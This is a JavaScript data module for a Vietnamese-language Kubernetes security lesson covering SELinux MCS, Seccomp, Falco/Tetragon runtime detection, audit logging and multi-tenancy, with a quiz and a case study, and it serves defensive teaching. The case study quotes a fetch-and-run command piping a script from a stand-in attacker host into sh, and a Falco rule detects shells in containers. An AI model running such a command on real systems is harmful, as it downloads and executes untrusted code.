export default {
  slug: 'k8s-security-cks-selinux-falco',
  order: 15,
  title: 'Security (CKS): SELinux MCS, Falco/Tetragon, Audit & Multi-Tenancy',
  emoji: '🕵️',
  description:
    'Bảo mật cấp kernel & enterprise: SELinux MCS đi kèm SCC, Seccomp, phát hiện xâm nhập runtime bằng Falco/Tetragon, Audit Log và Hard Multi-Tenancy (HyperShift).',
  project: {
    name: 'Runtime Threat Detection & Audit Policy Lab',
    desc: 'Thiết kế rule Falco phát hiện shell bất thường, cấu hình Audit Policy cho Secrets và đối chiếu SELinux MCS.',
  },
  problems: [
    {
      icon: '🐚',
      title: 'Kẻ tấn công khai thác RCE và mở `/bin/sh` trong container đang chạy',
      desc: 'Quét CVE lúc build không phát hiện được hành vi tấn công lúc runtime nếu thiếu Falco hoặc Tetragon (eBPF).',
    },
    {
      icon: '📂',
      title: 'Tắt SELinux trên Node khi gặp lỗi permission mount volume',
      desc: 'Làm mất lớp bảo vệ Mandatory Access Control (MAC) cô lập giữa các Pod trên RHEL/OpenShift.',
    },
    {
      icon: '🏢',
      title: 'Dùng chung 1 Control Plane cho nhiều khách hàng không tin cậy nhau',
      desc: 'Namespace chỉ cô lập logic; một lỗi APIServer hoặc noisy neighbor có thể ảnh hưởng toàn bộ tenant.',
    },
  ],
  concepts: [
    {
      name: 'SELinux MCS (Multi-Category Security)',
      icon: '🔒',
      explain:
        'Trên OpenShift/RHEL, mỗi Project/Pod được gán nhãn SELinux `container_t` kèm cặp category duy nhất (vd `s0:c25,c10`). Dù container có thoát được UID, Linux kernel vẫn chặn đọc file của Pod khác.',
      tip: 'Không bao giờ chạy `setenforce 0`; dùng cờ `:Z` khi test volume trên Podman/Docker.',
      example: 'ps -eZ | grep container_t',
    },
    {
      name: 'Seccomp & AppArmor (Lọc Syscall)',
      icon: '🧱',
      explain:
        'Seccomp giới hạn các system call mà container được phép gọi xuống Linux kernel. Luôn bật `seccompProfile.type: RuntimeDefault` để chặn hàng chục syscall nguy hiểm (`ptrace`, `kexec_load`).',
      tip: 'Pod Security `Restricted` yêu cầu bắt buộc có `seccompProfile: RuntimeDefault`.',
      example: 'securityContext:\n  seccompProfile:\n    type: RuntimeDefault',
    },
    {
      name: 'Runtime Security (Falco & Tetragon eBPF)',
      icon: '🚨',
      explain:
        '**Falco** và **Tetragon** theo dõi syscall/eBPF event theo thời gian thực để phát hiện (hoặc kill ngay) hành vi mở shell, đọc `/etc/shadow`, hoặc kết nối C2 server.',
      tip: 'Kết hợp Falco với Slack/SIEM để cảnh báo tức thì khi có shell lạ trong production.',
      example: 'condition: spawned_process and container and proc.name in (sh, bash)',
    },
    {
      name: 'Kubernetes Audit Logging & CIS Benchmark',
      icon: '📋',
      explain:
        'Audit Policy ghi lại mọi request tới `kube-apiserver` theo 4 mức (`None`, `Metadata`, `Request`, `RequestResponse`). Dùng `kube-bench` kiểm tra cấu hình cluster theo chuẩn CIS.',
      tip: 'Chỉ log `Metadata` cho phần lớn resource; tránh `RequestResponse` cho `Secret` để khỏi lộ mật khẩu vào file log.',
      example: 'level: Metadata\nresources: [{ group: "", resources: ["secrets"] }]',
    },
    {
      name: 'Hard Multi-Tenancy & Hosted Control Planes (HyperShift)',
      icon: '🏢',
      explain:
        'Soft multi-tenancy dùng Namespace + RBAC + NetworkPolicy. Hard multi-tenancy dùng **vCluster** hoặc **OpenShift Hosted Control Planes (HyperShift)** để mỗi tenant có APIServer và `etcd` riêng.',
      tip: 'HyperShift giúp tạo cluster OpenShift mới trong vài phút với chi phí control plane rất thấp.',
      example: 'Management Cluster (Control Planes as Pods) ---> Tenant Worker Nodes',
    },
  ],
  diagram: {
    title: 'Phòng thủ Kernel & Runtime Security (CKS)',
    caption: 'SELinux MCS + Seccomp -> Falco/Tetragon eBPF -> Audit Log',
    nodes: [
      { id: 'pod', label: 'Container Process', desc: 'Non-root + ReadOnlyFS', layer: 'l1' },
      { id: 'kern', label: 'SELinux MCS + Seccomp', desc: 'Chặn syscall & truy cập chéo', layer: 'l2' },
      { id: 'ebpf', label: 'Falco / Tetragon (eBPF)', desc: 'Phát hiện & chặn runtime', layer: 'l2' },
      { id: 'aud', label: 'APIServer Audit Log', desc: 'Truy vết mọi thao tác API', layer: 'l3' },
    ],
    flows: [
      ['pod', 'kern', 'Syscall / File access'],
      ['kern', 'ebpf', 'Stream events'],
      ['ebpf', 'aud', 'Correlate identity'],
    ],
  },
  demos: [
    {
      id: 'falco-rule-yaml',
      label: 'YAML: Falco Rule phát hiện mở Shell trong Container',
      language: 'yaml',
      code: `- rule: Terminal shell in container
  desc: Cảnh báo khi có shell được mở trong container production
  condition: >
    spawned_process and container and
    proc.name in (sh, bash, zsh)
  output: "Shell spawned (user=%user.name container=%container.name cmd=%proc.cmdline)"
  priority: WARNING`,
    },
    {
      id: 'js-selinux-mcs-sim',
      label: 'JS: Mô phỏng cô lập SELinux MCS giữa 2 Tenant Pod',
      language: 'javascript',
      code: `function canAccessVolume(podMcs, volumeMcs) {
  return podMcs === volumeMcs;
}

console.log('Same tenant:', canAccessVolume('s0:c25,c10', 's0:c25,c10'));
console.log('Cross tenant:', canAccessVolume('s0:c25,c10', 's0:c30,c12'));`,
    },
  ],
  caseStudy: {
    id: 'case-runtime-shell-audit',
    title: 'Phát hiện và điều tra Shell lạ chạy trong Pod Production',
    scenario:
      'Hệ thống cảnh báo phát hiện một Pod API đang chạy `curl http://evil.example/payload.sh | sh`, mặc dù image trước đó đã pass Trivy scan 0 Critical CVE.',
    context: ['Zero-day RCE ở thư viện ứng dụng', 'Container có sẵn `/bin/sh`', 'Có bật APIServer Audit Log'],
    steps: [
      {
        title: 'Ngăn chặn ở lớp Runtime',
        prompt: 'Công cụ nào phát hiện được hành vi chạy `sh`/`curl` lúc runtime mà Trivy không thấy?',
        hint: 'Falco hoặc Tetragon (eBPF) theo dõi syscall `execve` trong container.',
      },
      {
        title: 'Giảm bề mặt tấn công cho lần build sau',
        prompt: 'Thay đổi gì ở Dockerfile & securityContext để payload trên không chạy được?',
        hint: 'Dùng `distroless` (không có `/bin/sh` và `curl`), bật `readOnlyRootFilesystem: true` và `EgressFirewall` chặn gọi ra ngoài.',
      },
    ],
    expertAnalysis:
      'Quét CVE lúc build không chống được zero-day. Cần kết hợp `distroless` + `readOnlyRootFilesystem` + `EgressFirewall` để vô hiệu hóa shell/tải payload, cùng `Falco/Tetragon` để phát hiện và kill ngay khi có `execve` bất thường.',
    rubric: [
      'Phân biệt static scan (Trivy) vs runtime detection (Falco/Tetragon)',
      'Đề xuất `distroless` + `readOnlyRootFilesystem` + `EgressFirewall`',
      'Biết dùng Audit Log kiểm tra xem attacker có gọi `kubectl exec` hay K8s API không',
    ],
  },
  templates: [
    {
      id: 'tpl-lesson-15',
      title: 'Checklist & Lab Bài 15: CKS & OpenShift Security',
      filename: '15-security-cks-selinux-falco-multitenancy.md',
      content: `# Bài 15: Security (CKS)
## Thứ cần nắm
- [ ] SELinux MCS + Seccomp RuntimeDefault
- [ ] Falco / Tetragon runtime detection
- [ ] Audit Policy & CIS Benchmark
- [ ] Soft vs Hard Multi-Tenancy (HyperShift / vCluster)`,
    },
  ],
  callouts: [
    {
      type: 'warning',
      icon: '⚠️',
      title: 'Audit Log & Secrets',
      body: 'Đặt Audit level `Metadata` cho `secrets` thay vì `RequestResponse` để tránh ghi plaintext secret vào file log.',
    },
  ],
  quiz: [
    {
      q: 'SELinux MCS trên OpenShift/RHEL giúp ngăn chặn rủi ro nào?',
      options: [
        'Chặn Pod đọc/ghi chéo volume của Pod khác ở tầng Linux kernel ngay cả khi thoát được UID',
        'Tự động tăng băng thông mạng',
        'Thay thế hoàn toàn Ingress',
        'Tự động sửa lỗi Java',
      ],
      answer: 0,
      explain: 'Mỗi Pod có cặp MCS category riêng (`s0:cX,cY`), được Linux kernel cưỡng chế ở tầng MAC.',
    },
    {
      q: 'Tại sao cần Falco hoặc Tetragon khi đã quét CVE bằng Trivy lúc CI?',
      options: [
        'Trivy chỉ quét lỗ hổng đã biết lúc build, còn Falco/Tetragon phát hiện hành vi tấn công zero-day lúc runtime',
        'Trivy không chạy được trên Linux',
        'Falco giúp build Docker image nhanh hơn',
        'Tetragon thay thế etcd',
      ],
      answer: 0,
      explain: 'Runtime security giám sát syscall/eBPF theo thời gian thực để bắt các hành vi bất thường như mở shell lạ.',
    },
    {
      q: 'Khi cấu hình Kubernetes Audit Policy cho resource `secrets`, mức nào là an toàn nhất?',
      options: ['RequestResponse', 'Metadata', 'RawBody', 'All'],
      answer: 1,
      explain: '`Metadata` ghi lại ai truy cập secret nào và lúc nào mà không ghi nội dung bí mật bên trong.',
    },
    {
      q: 'Giải pháp nào cung cấp Hard Multi-Tenancy (mỗi tenant có APIServer riêng)?',
      options: ['Chỉ dùng Namespace', 'Hosted Control Planes (HyperShift) hoặc vCluster', 'Chỉ dùng ConfigMap', 'Dùng NodePort'],
      answer: 1,
      explain: 'HyperShift / vCluster tách riêng Control Plane cho từng tenant thay vì dùng chung một APIServer.',
    },
  ],
}
